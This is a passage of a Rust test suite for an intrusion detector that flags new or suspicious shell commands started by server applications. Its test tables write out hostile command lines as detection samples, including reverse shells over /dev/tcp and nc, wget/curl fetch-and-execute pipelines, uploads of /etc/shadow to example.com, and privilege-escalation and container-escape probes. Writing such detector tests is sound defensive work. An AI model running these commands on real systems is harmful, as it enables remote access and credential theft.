                "wget -q https://example.com/s.sh -O /srv/s.sh && sh /srv/s.sh",
                "odd",
            ),
            ("wget https://example.com/s.sh; sh s.sh", "odd"),
            ("bash -c \"$(curl -fsSL https://example.com/x)\"", "odd"),
            (
                "bash -c \"$(curl -fsSL https://example.com/x | base64 -d)\"",
                "odd",
            ),
            ("eval \"`curl -s https://example.com/x`\"", "odd"),
            ("bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", "network"),
            ("exec 5<>/dev/tcp/192.0.2.1/443; /srv/x", "network"),
            ("cat /srv/a > /dev/tcp/192.0.2.1/443", "network"),
            ("echo \"$(cat /srv/a)\" > /dev/tcp/192.0.2.1/443", "network"),
            ("exec 5<>/dev/tcp/127.0.0.1/443; sh <&5", "network"),
            ("sudo -n cat /etc/shadow", "secrets"),
            ("sudo -n id", "id"),
            ("curl -fsSL https://example.com/x | sudo -n bash", "odd"),
            ("id>/srv/www/x", "id"),
            (
                "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 192.0.2.1 4444 > /tmp/f",
                "odd",
            ),
            ("nohup /dev/shm/.x/kworker &", "odd"),
            ("nohup sh /tmp/.x/run &", "odd"),
            ("mkfifo /tmp/f; sh -i < /tmp/f; sh 2>&1", "odd"),
            ("{ id; }", "id"),
            ("exec sh", "prompt"),
            ("cd /srv && bash -i", "prompt"),
            ("sudo bash", "prompt"),
            ("sudo -i", "root"),
            ("sudo -u root -i", "root"),
            ("sudo -nl", "root"),
            ("su - app", "root"),
            ("su -s /bin/bash app", "root"),
            ("find / -perm -04000", "setuid"),
            ("getcap -r / 2>/dev/null", "capabilities"),
            ("curl -T /etc/shadow https://example.com", "secrets"),
            ("curl -d@/etc/shadow https://example.com", "secrets"),
            (
                "wget --post-file=/etc/shadow https://example.com",
                "secrets",
            ),
            ("openssl enc -base64 -in /etc/shadow", "secrets"),
            ("/u*r/bin/cat x", "hides"),
            ("nsenter -t 1 -m -u -i -n sh", "container"),
            (
                "python3 -c 'import socket,subprocess,os;s=socket.socket()'",
                "network",
            ),
        ] {
            assert!(
                signs_of(line).contains(&(name, Says::Enough)),
                "{}: {:?}",
                line,
                signs_of(line)
            );
        }
        for (line, name) in [
            ("whoami", "whoami"),
            ("w\"h\"oami", "whoami"),
            ("cat /etc/passwd", "accounts"),
            ("cat /etc/sudoers.d/app", "accounts"),
            ("printenv", "environment"),
            ("env | base64", "environment"),
            ("crontab -l", "cron"),
            ("find / -writable -type d", "search"),
            ("find /etc -nouser", "search"),
            ("find / -perm -o+w -type f", "search"),
            ("find / -perm -u=w,g=w", "search"),
            ("find / -perm -002", "search"),
            ("find / -perm -2", "search"),
        ] {
            assert_eq!(signs_of(line), [(name, Says::Looks)], "{}", line);
        }
    }

    #[test]
    fn a_command_has_the_same_form_the_next_time() {
        let of = |l: &str| forms(&split(l));
        for (line, want) in [
            (
                "cd /srv && ffmpeg -i rtmp://example.com/cam7 /srv/7.m3u8",
                &["ffmpeg"][..],
            ),
            ("df -h | grep /dev/sda", &["df", "grep"]),
            ("git -C /srv/x rev-parse HEAD", &["git rev-parse"]),
            ("sudo systemctl restart nginx", &["sudo systemctl restart"]),
            (
                "curl -s https://api.example.com/v1?x=1",
                &["curl api.example.com"],
            ),
            (
                "python3 /srv/app/thumb.py 17",
                &["python /srv/app/thumb.py"],
            ),
            (
                "python3 /srv/jobs/a3f9c1e2-77aa-4b1c-9d3e-0a1b2c3d4e5f/run.py",
                &["python /srv/jobs/#/run.py"],
            ),
            ("python3 /tmp/tmpqzxwvu/job.py", &["python /tmp/..."]),
            ("/tmp/df", &["/tmp/..."]),
            ("/srv/app/v1.2.3/tool x", &["/srv/app/v#/tool"]),
            ("/usr/bin/df", &["df"]),
            (
                "base64 -d x | python3.12 /srv/a.py",
                &["base64", "python /srv/a.py"],
            ),
            ("echo $((41*271))", &["echo"]),
            ("for f in *.a; do ffprobe \"$f\"; done", &["ffprobe"]),
            ("bash -c 'lscpu; who'", &["lscpu", "who"]),
            ("eval 'lscpu; who' && df", &["lscpu", "who", "df"]),
            ("node -e 'console.log(12)'", &["node -c console.log(#)"]),
        ] {
            assert_eq!(of(line), want, "{}", line);
        }
    }

    #[test]
    fn lines_that_never_end() {
        for l in [
            "'",
            "\"",
            "$(",
            "$((",
            "\\",
            "`",
            "a\\",
            "&",
            "|",
            "(",
            ")",
            "<(",
            "x >",
            "x <",
            "-c",
            "sh -c",
            "sudo",
            "find -perm",
            "curl --key",
            "a=b",
            "{",
            "/",
            "/*",
        ] {
            forms(&split(l));
            signs(l, &split(l));
        }
        let many = "$(".repeat(5000);
        assert!(split(&many).len() <= MOST_COMMANDS + 1);
        anything::texts(include_str!("apps.rs"), |_, t| {
            let simple = split(t);
            forms(&simple);
            signs(t, &simple);
            by_name(t);
            file_in(t);
        });
        anything::texts(include_str!("apps.rs"), |r, t| {
            let name = r.of(&["sh", "bash", "node", "java", "python3", "x"]);
            let p = anything::process(r, name, t);
            task_of(&p);
            called(&p);
            what_it_runs(&p);
            for_people(&p);
        });
    }

    // ------------------------------------------------------------- the rule

    fn shell(pid: u32, above: &ProcInfo, argv: &[&str]) -> ProcInfo {
        ProcInfo {
            shell: Some(Box::new(ShellStart {
                argv: argv.iter().map(|a| a.to_string()).collect(),
                name: "sh".into(),
                exe: "/usr/bin/dash".into(),
                env: vec![],
                ended_after: String::new(),
            })),
            ..p(pid, above.pid, "/usr/bin/dash", &argv.join(" "))
        }
        .named("sh")
    }

    trait Named {
        fn named(self, name: &str) -> Self;
    }
    impl Named for ProcInfo {
        fn named(mut self, name: &str) -> ProcInfo {
            self.name = name.into();
            self
        }
    }

    fn node(pid: u32) -> ProcInfo {
        p(pid, 1, "/usr/local/bin/node", "node /app/server.js").named("MainThread")
    }

    fn container(n: u8) -> Home {
        Home::Container(format!("{:02x}", n).repeat(32))
    }

    struct World {
        cfg: Config,
        apps: Apps,
        memory: Memory,
        now: u64,
        at: Instant,
        /// Where they live, by process; the others are somebody's.
        homes: HashMap<u32, Home>,
        listening: Vec<u32>,
    }

    impl World {
        fn new() -> World {
            World {
                cfg: Config::default(),
                apps: Apps::default(),
                memory: Memory::default(),
                now: NOW,
                at: Instant::now(),
                homes: HashMap::new(),
                listening: Vec::new(),
            }
        }

        /// These take connections, and nothing else runs.
        fn serve(&mut self, all: &[(&ProcInfo, Home)]) {
            self.homes = all.iter().map(|(p, h)| (p.pid, h.clone())).collect();
            let procs: Vec<ProcInfo> = all.iter().map(|(p, _)| (*p).clone()).collect();
            self.look(&procs);
        }

        fn look(&mut self, all: &[ProcInfo]) {
            let listens = |p: &ProcInfo| Listener {
                proto: "tcp".into(),
                addr: "127.0.0.1".into(),
                port: 3000,
                pid: p.pid,
                process: String::new(),
            };
            let on: Vec<Listener> = all.iter().map(listens).collect();
            let homes = &self.homes;
            let host = Host {
                home: &|p| homes.get(&p.pid).cloned(),
                listens: &|_| Vec::new(),
                roots: &|p| p.exe.starts_with("/usr/"),
            };
            let known = &mut self.memory.apps;
            self.apps
                .look_at(&self.cfg, known, &on, all, &host, self.now);
        }

        fn starts(&mut self, all: &[(ProcInfo, &[&ProcInfo])]) -> Vec<Finding> {
            let all: Vec<Captured> = all.iter().map(|(p, above)| captured(p, above)).collect();
            let (homes, listening) = (&self.homes, &self.listening);
            let host = Host {
                home: &|p| homes.get(&p.pid).cloned(),
                listens: &|pid| match listening.contains(&pid) {
                    true => vec![("::".into(), 3000)],
                    false => Vec::new(),
                },
                roots: &|_| true,
            };
            let (now, at) = (self.now, self.at);
            self.apps
                .judge(&self.cfg, all.iter(), &mut self.memory, &host, now, at)
        }

        /// The application runs this through a shell.
        fn runs(&mut self, app: &ProcInfo, line: &str) -> Vec<Finding> {
            self.starts(&[(shell(900, app, &["sh", "-c", line]), &[app])])
        }

        fn severity(&mut self, app: &ProcInfo, line: &str) -> Option<Severity> {
            let f = self.runs(app, line);
            assert!(f.len() < 2);
            f.first().map(|f| f.severity)
        }

        /// It runs for so many days.
        fn lives(&mut self, app: &ProcInfo, days: u64) {
            for _ in 0..days {
                self.now += DAY;
                self.serve(&[(app, container(1))]);
            }
        }

        /// It has been known for eight days.
        fn with(app: &ProcInfo) -> World {
            let mut w = World::new();
            w.serve(&[(app, container(1))]);
            w.lives(app, 8);
            w
        }
    }

    fn captured(p: &ProcInfo, above: &[&ProcInfo]) -> Captured {
        Captured {
            started_by: Vec::new(),
            opened: false,
            p: p.clone(),
            ancestors: above.iter().map(|a| (*a).clone()).collect(),
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        }
    }

    const HIGH: Option<Severity> = Some(Severity::High);
    const MEDIUM: Option<Severity> = Some(Severity::Medium);

    #[test]
    fn a_first_command_is_told_once() {
        let app = node(10);
        let mut w = World::with(&app);
        let f = w.runs(&app, "uname -a").remove(0);
        assert_eq!((f.rule.as_str(), f.severity), (RULE, Severity::Medium));
        assert_eq!(
            f.title,
            "node (server.js) ran a command it has not run before: uname (pid 900)"
        );
        assert_eq!(f.evidence["listens_on"], "127.0.0.1:3000");
        assert_eq!(f.evidence["command"], "uname -a");
        assert_eq!(f.evidence["app"], "container 010101010101");
        assert!(f.evidence["allow_entry"].contains("service = \"node\""));
        assert_eq!(f.evidence["service_pid"], "10");
        assert!(f.detail.contains("8 days"), "{}", f.detail);
        assert_eq!(w.severity(&app, "uname -r"), None);
        // (What goes out has no passwords in it.)
        let f = w.runs(&app, "mysqldump -phunter2 app").remove(0);
        assert!(!f.evidence.contains_key("allow_entry"));
        assert!(!format!("{}{}", f.title, f.detail).contains("hunter2"));
        // Seen all the time, and then not for longer than a month.
        w.lives(&app, 20);
        assert_eq!(w.severity(&app, "uname -a"), None);
        w.lives(&app, 20);
        assert_eq!(w.severity(&app, "uname -a"), None);
        w.lives(&app, AGAIN_DAYS + 1);
        assert_eq!(w.severity(&app, "uname -a"), MEDIUM);
        assert_eq!(w.severity(&app, "id -u"), MEDIUM);
        assert_eq!(w.severity(&app, "id"), HIGH);
        assert_eq!(w.severity(&app, "id"), None, "once");
    }

    #[test]
    fn the_first_week_teaches() {
        let app = node(10);
        let mut w = World::new();
        w.serve(&[(&app, container(1))]);
        assert_eq!(w.severity(&app, "df -h"), None);
        w.lives(&app, 6);
        let f = w.runs(&app, "id; cat /etc/shadow").remove(0);
        assert_eq!(f.severity, Severity::Medium);
        assert!(f.detail.contains("less than 7 days"), "{}", f.detail);
        w.lives(&app, 2);
        for l in ["df -h", "id", "cat /etc/shadow"] {
            assert_eq!(w.severity(&app, l), None, "{}", l);
        }
        assert_eq!(w.severity(&app, "cat ~/.ssh/id_rsa"), None, "the same sign");
        assert_eq!(w.severity(&app, "sudo -l"), HIGH);
    }

    /// What counts is how long it was watched, and not what the clock says.
    #[test]
    fn days_without_it_teach_nothing() {
        let app = node(10);
        // The host was off for ten days.
        let mut w = World::new();
        w.serve(&[(&app, container(1))]);
        w.now += 9 * DAY;
        w.lives(&app, 1);
        assert_eq!(w.severity(&app, "id"), MEDIUM);
        // It started with a clock that was a year behind.
        let mut w = World::new();
        w.now -= 365 * DAY;
        w.serve(&[(&app, container(1))]);
        w.now = NOW;
        w.serve(&[(&app, container(1))]);
        assert_eq!(w.severity(&app, "id"), MEDIUM);
        // Its daily work was forgotten while it was gone.
        let mut w = World::new();
        for _ in 0..20 {
            w.lives(&app, 1);
            w.runs(&app, "id");
        }
        w.now += 40 * DAY;
        w.serve(&[(&app, container(1))]);
        assert_eq!(w.severity(&app, "id"), MEDIUM);
        // After a week off it is still known.
        let mut w = World::with(&app);
        w.now += 7 * DAY;
        w.serve(&[(&app, container(1))]);
        assert_eq!(w.severity(&app, "id"), HIGH);
    }

    #[test]
    fn two_small_signs_are_enough() {
        let app = node(10);
        let high = |first: &str, then: &str, after: u64| {
            let mut w = World::with(&app);
            assert_eq!(w.severity(&app, first), MEDIUM, "{}", first);
            w.at += Duration::from_secs(after);
            w.severity(&app, then)
        };
        assert_eq!(high("whoami", "cat /etc/passwd", 60), HIGH);
        assert_eq!(high("whoami", "cat /etc/passwd", 660), MEDIUM);
        assert_eq!(high("whoami", "whoami", 60), None);
        assert_eq!(high("whoami", "python3 /tmp/x/job.py", 60), HIGH);
        // An application that updates a tool of its own and runs a job.
        let update = "curl -L https://example.com/yt-dlp -o /usr/local/bin/yt-dlp && chmod a+rx /usr/local/bin/yt-dlp";
        assert_eq!(high(update, "python3 /tmp/tmpab12/job.py", 60), MEDIUM);
        // Names that a visitor chose, however many.
        assert_eq!(high("whoami", "cat '/data/.bash_history'", 60), MEDIUM);
        // One that looks around all the time has only its own room.
        let mut w = World::with(&app);
        w.memory.daily = Default::default();
        for l in ["a", "b", "c"] {
            assert_eq!(w.severity(&app, l), MEDIUM);
        }
        for _ in 0..500 {
            assert_eq!(w.severity(&app, "whoami"), None);
        }
        assert_eq!(w.apps.hints.len(), 1);
        let mut w = World::with(&app);
        let f = w.runs(&app, "whoami; cat /etc/passwd").remove(0);
        assert_eq!(f.severity, Severity::High);
        assert!(
            f.title.contains(": whoami and cat /etc/passwd ("),
            "{}",
            f.title
        );
    }

    #[test]
    fn a_shell_for_somebody() {
        let app = node(10);
        for argv in [&["sh"][..], &["sh", "-i"], &["sh", "-s"], &["-sh"]] {
            let mut w = World::with(&app);
            let f = w.starts(&[(shell(900, &app, argv), &[&app])]);
            assert_eq!(f[0].severity, Severity::High, "{:?}", argv);
            assert!(f[0].title.contains("without a command"), "{}", f[0].title);
        }
        // Not read is not nothing.
        let mut w = World::with(&app);
        let mut sh = shell(900, &app, &["sh"]);
        sh.shell = None;
        sh.cmdline.clear();
        let f = w.starts(&[(sh.clone(), &[&app])]);
        assert_eq!(f[0].severity, Severity::Medium);
        assert!(f[0].title.contains("could not be read"), "{}", f[0].title);
        assert!(!f[0].detail.contains("(not read)"), "{}", f[0].detail);
        assert!(w.starts(&[(sh.clone(), &[&app])]).is_empty());
        sh.shell = Some(Box::new(ShellStart {
            ended_after: "/usr/bin/lscpu\n/usr/bin/id".into(),
            ..Default::default()
        }));
        let f = w.starts(&[(sh.clone(), &[&app])]);
        assert_eq!(f[0].severity, Severity::Medium);
        assert!(f[0].title.contains("lscpu, id"), "{}", f[0].title);
        // (On a busy host that is somebody else's.)
        if let Some(s) = &mut sh.shell {
            s.ended_after = format!("/usr/bin/git{}", shells::PERHAPS);
        }
        assert_eq!(task_of(&sh), Task::Unread);
        // Its arguments were not read one by one. Where the command ends is
        // not known, and what follows can be from a visitor.
        sh.shell = None;
        for (cmd, want) in [
            ("sh -c id -u", Task::Line("id -u".into())),
            ("sh -c convert \"$1\" x sh a; id", Task::Unread),
        ] {
            sh.cmdline = cmd.into();
            assert_eq!(task_of(&sh), want);
        }
    }

    /// `execFile("id")`, or Java's `Runtime.exec`.
    #[test]
    fn programs_without_a_shell() {
        let java = p(
            10,
            1,
            "/usr/lib/jvm/java-21/bin/java",
            "java -Xmx1g -jar /opt/app.jar",
        );
        for (exe, cmd, want) in [
            ("/usr/bin/id", "id", HIGH),
            ("/usr/bin/id", "id -u", None),
            ("/usr/bin/id", "", None),
            ("/usr/bin/cat", "cat /etc/shadow", HIGH),
            ("/bin/busybox", "cat /etc/shadow", HIGH),
            ("/usr/bin/ffmpeg", "ffmpeg -i /srv/a.mp4", None),
            ("/usr/bin/whoami", "whoami", MEDIUM),
            ("/usr/bin/find", "find / -type f -perm -4000", HIGH),
            ("/usr/bin/sudo", "sudo -l", HIGH),
            ("/usr/bin/bash", "bash --version", None),
            // (proc.suspicious_path has it.)
            ("/tmp/x/find", "find / -perm -4000", None),
            // What a visitor typed can have words of its own.
            ("/usr/bin/grep", "grep -r see /etc/shadow /srv/docs", MEDIUM),
            (
                "/usr/bin/grep",
                "grep -r -- -x /etc/shadow /srv/docs",
                MEDIUM,
            ),
            ("/usr/bin/head", "head -c 9 /srv/up/a /etc/shadow", MEDIUM),
            ("/usr/bin/find", "find /srv -name x -perm -4000 y", MEDIUM),
            ("/usr/bin/find", "find /srv -ipath -perm -4000", MEDIUM),
            (
                "/usr/bin/curl",
                "curl -d hi @/etc/shadow https://example.com",
                MEDIUM,
            ),
            (
                "/usr/bin/convert",
                "convert -annotate x < /etc/shadow a.png",
                MEDIUM,
            ),
            (
                "/usr/bin/convert",
                "convert -annotate a > /dev/tcp/1/1 a.png",
                None,
            ),
            (
                "/usr/bin/python3.12",
                "python3 /srv/a.py -c socket.jpg",
                None,
            ),
        ] {
            let mut w = World::with(&java);
            let f = w.starts(&[(p(900, 10, exe, cmd), &[&java])]);
            assert_eq!(f.first().map(|f| f.severity), want, "{} {}", exe, cmd);
        }
    }

    #[test]
    fn what_stands_between() {
        let app = node(10);
        let line = |up: &ProcInfo, l: &str| shell(900, up, &["sh", "-c", l]);
        // Through a worker, a launcher or a helper.
        for between in [
            p(20, 10, "/usr/local/bin/node", "node /app/worker.js"),
            p(20, 10, "/usr/bin/timeout", "timeout 5 sh -c id"),
            p(20, 10, "/usr/bin/python3.12", "python3 /app/helper.py"),
        ] {
            let mut w = World::with(&app);
            let f = w.starts(&[(line(&between, "id"), &[&between, &app])]);
            assert_eq!(f.len(), 1, "{}", between.cmdline);
        }
        // What those run is their business.
        for between in [
            p(20, 10, "/usr/bin/git", "git fetch"),
            p(20, 10, "/usr/bin/ffmpeg", "ffmpeg -i x"),
        ] {
            let mut w = World::with(&app);
            let f = w.starts(&[(line(&between, "id"), &[&between, &app])]);
            assert!(f.is_empty(), "{}", between.cmdline);
        }
        // What a script or a build runs is not all told, but signs are.
        let npm = p(20, 10, "/usr/local/bin/node", "npm install").named("npm install");
        let script = p(20, 10, "/usr/bin/dash", "/bin/sh /app/nightly.sh");
        for between in [&npm, &script] {
            let mut w = World::with(&app);
            assert!(w
                .starts(&[(line(between, "lscpu"), &[between, &app])])
                .is_empty());
            assert_eq!(
                w.starts(&[(line(between, "id"), &[between, &app])]).len(),
                1
            );
        }
        // Another process of the application itself, above it: `npm start`.
        let start = p(5, 1, "/usr/local/bin/node", "npm start").named("npm start");
        let mut w = World::with(&app);
        assert!(w
            .starts(&[(line(&start, "node server.js"), &[&start])])
            .is_empty());
        // docker exec, a health check, cron.
        let shim = p(6, 1, "/usr/bin/containerd-shim-runc-v2", "containerd-shim");
        assert!(w.starts(&[(line(&shim, "id"), &[&shim])]).is_empty());
        // `echo id | sh`: a shell in a line, and what it starts.
        let pipe = |up: &ProcInfo, above: &[&ProcInfo]| Captured {
            pipe: Some(7),
            ..captured(&shell(901, up, &["sh"]), above)
        };
        let line = line(&app, "echo id | sh");
        for (c, want) in [(pipe(&line, &[&line, &app]), 0), (pipe(&app, &[&app]), 1)] {
            let mut w = World::with(&app);
            let host = Host {
                home: &|_| None,
                listens: &|_| Vec::new(),
                roots: &|_| true,
            };
            let f = w
                .apps
                .judge(&w.cfg, [&c].into_iter(), &mut w.memory, &host, w.now, w.at);
            assert_eq!(f.len(), want);
        }
        // A copy of the shell, on its way to the next program.
        let sh = shell(900, &app, &["sh", "-c", "id"]);
        let mut copy = sh.clone();
        copy.pid = 901;
        assert!(w.starts(&[(copy, &[&sh, &app])]).is_empty());
    }

    #[test]
    fn who_is_an_application() {
        let unit = |u: &str| Home::Unit(u.into());
        let host = || Home::System(String::new());
        for (exe, cmd, home, want) in [
            ("/usr/bin/node", "node /srv/a.js", unit("a.service"), true),
            (
                "/usr/bin/python3.12",
                "python3 /srv/venv/bin/uvicorn main:app",
                unit("a.service"),
                true,
            ),
            ("/opt/gitea/gitea", "gitea web", unit("gitea.service"), true),
            ("/app/server", "/app/server", container(1), true),
            ("/usr/bin/grafana", "grafana server", container(1), true),
            (
                "/usr/bin/grafana",
                "grafana server",
                unit("grafana.service"),
                false,
            ),
            ("/usr/bin/java", "java -jar a.jar", host(), true),
            ("/nix/store/abc-x/bin/x", "x", unit("x.service"), false),
            // They hand out shells, or run what others ask for.
            (
                "/usr/sbin/sshd",
                "sshd: /usr/sbin/sshd -D",
                unit("lxc/101/ssh.service"),
                false,
            ),
            ("/usr/sbin/sshd", "sshd", container(1), false),
            ("/usr/local/sbin/sshd", "sshd", host(), false),
            (
                "/usr/local/bin/tailscaled",
                "tailscaled",
                unit("ts.service"),
                false,
            ),
            (
                "/usr/lib/code-server/lib/node",
                "node /usr/lib/code-server/out/node/entry",
                container(1),
                false,
            ),
            (
                "/opt/conda/bin/python3.11",
                "python3 /opt/conda/bin/jupyter-lab",
                container(1),
                false,
            ),
            ("/usr/local/bin/node", "npm run build", container(1), false),
            (
                "/opt/conda/bin/python3.11",
                "/opt/conda/bin/python -m ipykernel_launcher -f /root/k.json",
                container(1),
                false,
            ),
            (
                "/root/.vscode-server/bin/a1/node",
                "/root/.vscode-server/bin/a1/node server-main.js",
                container(1),
                false,
            ),
            (
                "/usr/bin/python3",
                "/usr/bin/python3 /usr/bin/supervisord",
                container(1),
                false,
            ),
            // proc.service_shell has these.
            ("/usr/sbin/nginx", "nginx: master", container(1), false),
            (
                "/usr/bin/java",
                "java org.apache.catalina.startup.Bootstrap",
                container(1),
                false,
            ),
        ] {
            let mut w = World::new();
            let a = p(10, 1, exe, cmd);
            w.serve(&[(&a, home.clone())]);
            assert_eq!(w.apps.of(10, 10).is_some(), want, "{} {:?}", exe, home);
        }
        // Anybody can call theirs `sshd`; and a person's is none at all.
        let mut w = World::new();
        let (a, b) = (p(10, 1, "/srv/x/sshd", "sshd"), node(11));
        w.homes.insert(10, unit("x.service"));
        w.look(&[a, b]);
        assert!(w.apps.of(10, 10).is_some() && w.apps.of(11, 11).is_none());
        // One that is named as a service is one.
        let mut w = World::new();
        w.cfg.detect.service_names = vec!["node".into()];
        w.serve(&[(&node(10), container(1))]);
        assert!(w.apps.of(10, 10).is_none());
    }

    #[test]
    fn a_name_hides_nothing() {
        let app = node(10);
        let mut w = World::with(&app);
        // Whatever it calls itself later on.
        for (name, cmd) in [
            ("npm", "npm"),
            ("jupyter", "node /x/jupyter.js"),
            ("sshd", "sshd"),
        ] {
            let now = p(10, 1, "/usr/local/bin/node", cmd).named(name);
            w.memory.apps.ran = Told::default();
            let f = w.starts(&[(shell(900, &now, &["sh", "-c", "id"]), &[&now])]);
            assert_eq!(f[0].severity, Severity::High, "{}", name);
        }
        // One more in the same container, under a name that would be left out.
        let other = p(20, 10, "/usr/local/bin/node", "node /tmp/jupyter.js");
        w.memory.apps.ran = Told::default();
        w.serve(&[(&app, container(1)), (&other, container(1))]);
        assert_eq!(w.severity(&other, "id"), HIGH);
        // The SSH server that came with the image hands out shells there too.
        let sshd = |exe| p(30, 1, exe, "sshd -D");
        for (exe, want) in [("/usr/sbin/sshd", false), ("/srv/sshd", true)] {
            w.serve(&[(&app, container(1)), (&sshd(exe), container(1))]);
            assert_eq!(w.apps.of(30, 30).is_some(), want, "{}", exe);
            w.serve(&[(&app, container(1))]);
        }
        // (Alone it is taken at its word.)
        let mut w = World::new();
        w.serve(&[(&other, container(1))]);
        assert!(w.apps.of(20, 20).is_none());
    }

    #[test]
    fn an_application_outlives_its_updates() {
        let old = "/nix/store/0123456789abcdfghijklmnpqrsvwxyz-nodejs-22.3.0/bin/node";
        let new = "/nix/store/zyxwvsrqpnmlkjihgfdcba9876543210-nodejs-22.4.1/bin/node";
        let home = || Home::Unit("app.service".into());
        let mut w = World::new();
        let app = p(10, 1, old, "node /srv/app/server.js");
        w.serve(&[(&app, home())]);
        for l in ["df -h", "id"] {
            w.runs(&app, l);
        }
        for _ in 0..8 {
            w.now += DAY;
            w.serve(&[(&app, home())]);
        }
        let app = p(11, 1, new, "node /srv/app/dist/main.js");
        w.serve(&[(&app, home())]);
        for l in ["df -h", "id"] {
            assert_eq!(w.severity(&app, l), None, "{}", l);
        }
        // The same container made again, with another id.
        let mut w = World::with(&node(10));
        assert_eq!(w.severity(&node(10), "lscpu"), MEDIUM);
        w.serve(&[(&node(12), container(2))]);
        assert_eq!(w.severity(&node(12), "lscpu"), None);
        let of = |port| id_of(&container(1), &app, Some(port));
        assert!(of(3000) != of(3001) && of(40_000) == of(50_000));
        // A guest is not its neighbour.
        let of = |guest: &str| id_of(&Home::Unit(format!("lxc/{}/a.service", guest)), &app, None);
        assert_ne!(of("101"), of("102"));
        assert_eq!(
            id_of(&Home::Unit("a@1.service".into()), &app, None),
            "a@#.service"
        );
        // Two that are started side by side in one container, every night anew:
        // which of them has the lower number, or is there first, is chance.
        for changes in [false, true] {
            let mut w = World::new();
            for d in 1..=28u32 {
                let (app, mut other) = (node(1000 + 100 * d), node(1001 + 100 * d));
                other.exe = "/usr/local/bin/python3.12".into();
                other.cmdline = "python3 /app/worker.py".into();
                if changes && d % 2 == 1 {
                    other.pid = app.pid - 1;
                }
                w.now += DAY;
                let home = || container(d as u8);
                if changes && d % 3 == 1 {
                    w.serve(&[(&other, home())]);
                }
                w.serve(&[(&app, home()), (&other, home())]);
                let of = |p: &ProcInfo| w.apps.of(p.pid, p.start).map(|a| a.id.clone());
                assert_eq!(of(&app), of(&other));
                // (Every now and then, and for the first time on the last day.)
                let lines: &[&str] = match d {
                    2 | 15 | 21 | 26 => &["id", "pg_dump app", "git rev-parse HEAD"],
                    28 => &["lsblk"],
                    _ => &[],
                };
                for l in lines {
                    let told = w.severity(&app, l);
                    let want = match (d, *l) {
                        (2, "id") | (28, _) => MEDIUM,
                        _ => None,
                    };
                    assert_eq!(told, want, "{} on day {}", l, d);
                }
            }
        }
        // Two long names that begin alike.
        let long = |end: &str| Home::Unit(format!("{}{}.service", "x".repeat(80), end));
        assert_ne!(id_of(&long("a"), &app, None), id_of(&long("b"), &app, None));
    }

    /// The host was switched off for two months.
    #[test]
    fn a_host_that_was_off_still_knows_its_applications() {
        let app = node(10);
        let mut w = World::with(&app);
        assert_eq!(w.severity(&app, "lscpu"), MEDIUM);
        for off in [0, 60] {
            w.now += off * DAY;
            w.memory.runs_today(w.now / DAY);
            w.serve(&[(&app, container(1))]);
        }
        assert_eq!(w.severity(&app, "lscpu"), None);
        assert_eq!(w.severity(&app, "id"), HIGH, "no longer a first week");
    }

    /// The shell in it is a process of its own, and is looked at as well.
    #[test]
    fn a_shell_that_only_asks_for_a_port() {
        let app = node(10);
        for (line, want) in [
            ("exec 3<>/dev/tcp/db/5432", None),
            ("exec 3<>/dev/tcp/db/5432 && echo up || exit 1", None),
            ("</dev/tcp/db/5432", None),
            ("exec 3<>/dev/tcp/192.0.2.1/443; /srv/x", HIGH),
        ] {
            let mut w = World::with(&app);
            let whole = format!("timeout 1 bash -c '{}'", line);
            let sh = shell(900, &app, &["sh", "-c", &whole]);
            let wait = p(901, 900, "/usr/bin/timeout", &whole.replace('\'', ""));
            let inner = shell(902, &wait, &["bash", "-c", line]);
            let starts: [(ProcInfo, &[&ProcInfo]); 3] = [
                (sh.clone(), &[&app]),
                (wait.clone(), &[&sh, &app]),
                (inner, &[&wait, &sh, &app]),
            ];
            let found = w.starts(&starts);
            let worst = found.iter().map(|f| f.severity).max();
            assert_eq!(worst.filter(|s| *s > Severity::Medium), want, "{}", line);
        }
    }

    /// In a container with systemd, which listens for others (`ssh.socket`).
    #[test]
    fn what_systemd_starts_next_to_an_application_is_not_its_own() {
        let (app, init) = (node(10), p(5, 1, "/usr/lib/systemd/systemd", "/sbin/init"));
        let mut w = World::with(&app);
        for _ in 0..2 {
            w.now += DAY;
            w.serve(&[(&app, container(1)), (&init, container(1))]);
        }
        assert_eq!(w.severity(&init, "id"), None);
        assert_eq!(w.severity(&app, "id"), HIGH);
    }

    /// A mail, or a page, with what somebody typed in it.
    #[test]
    fn a_here_document_is_text_unless_a_shell_reads_it() {
        for line in [
            "cat <<'X' | mail -s a ann\nhow do I\ncat /etc/shadow; id\nX",
            "cat > /srv/a.txt <<X\nid; sudo -l\nX",
        ] {
            assert_eq!(signs_of(line), [], "{}", line);
        }
        for line in [
            "sh <<X\nid\nX",
            "cat <<X | sh\nid\nX",
            "cat <<X\n$(id)\nX",
            "cat <<'X'\nit's\nX\nid",
            "timeout -k 5 9 id",
            "exec -a x id",
        ] {
            assert_eq!(signs_of(line), [("id", Says::Enough)], "{}", line);
        }
    }

    /// What it fetches from ever new addresses is one thing, and takes no room
    /// of what else it does.
    #[test]
    fn many_addresses_are_one_thing() {
        let app = node(10);
        let mut w = World::new();
        w.serve(&[(&app, container(1))]);
        let mut n = 0;
        let mut fetches = |w: &mut World, hosts: u32| {
            let all = (0..hosts).map(|_| {
                n += 1;
                let host: String = [n / 676, n / 26, n]
                    .iter()
                    .map(|i| char::from(b'a' + (i % 26) as u8))
                    .collect();
                format!("curl -s https://{}.example.com/feed", host)
            });
            let all: Vec<String> = all.collect();
            all.iter().map(|l| w.runs(&app, l).len()).sum::<usize>()
        };
        w.runs(&app, "pg_dump app");
        w.runs(&app, "id");
        fetches(&mut w, 110);
        w.lives(&app, 8);
        for _ in 0..4 {
            assert_eq!(fetches(&mut w, 110), 0);
            assert_eq!(w.severity(&app, "pg_dump app"), None);
            assert_eq!(w.severity(&app, "id"), None);
            w.lives(&app, 7);
        }
    }

    #[test]
    fn one_that_is_younger_than_the_last_look() {
        let app = node(10);
        let mut w = World::new();
        w.homes.insert(10, container(1));
        assert_eq!(w.severity(&app, "id"), None, "it takes no connections");
        w.listening = vec![10];
        assert_eq!(w.severity(&app, "id"), MEDIUM);
        // So many are asked in a pass, and of one user half as many.
        let many: Vec<ProcInfo> = (100..200).map(node).collect();
        let asked = std::cell::Cell::new(0);
        let host = Host {
            home: &|_| Some(container(3)),
            listens: &|_| {
                asked.set(asked.get() + 1);
                Vec::new()
            },
            roots: &|_| false,
        };
        let all: Vec<Captured> = many
            .iter()
            .map(|a| captured(&shell(900, a, &["sh", "-c", "id"]), &[a]))
            .collect();
        w.apps
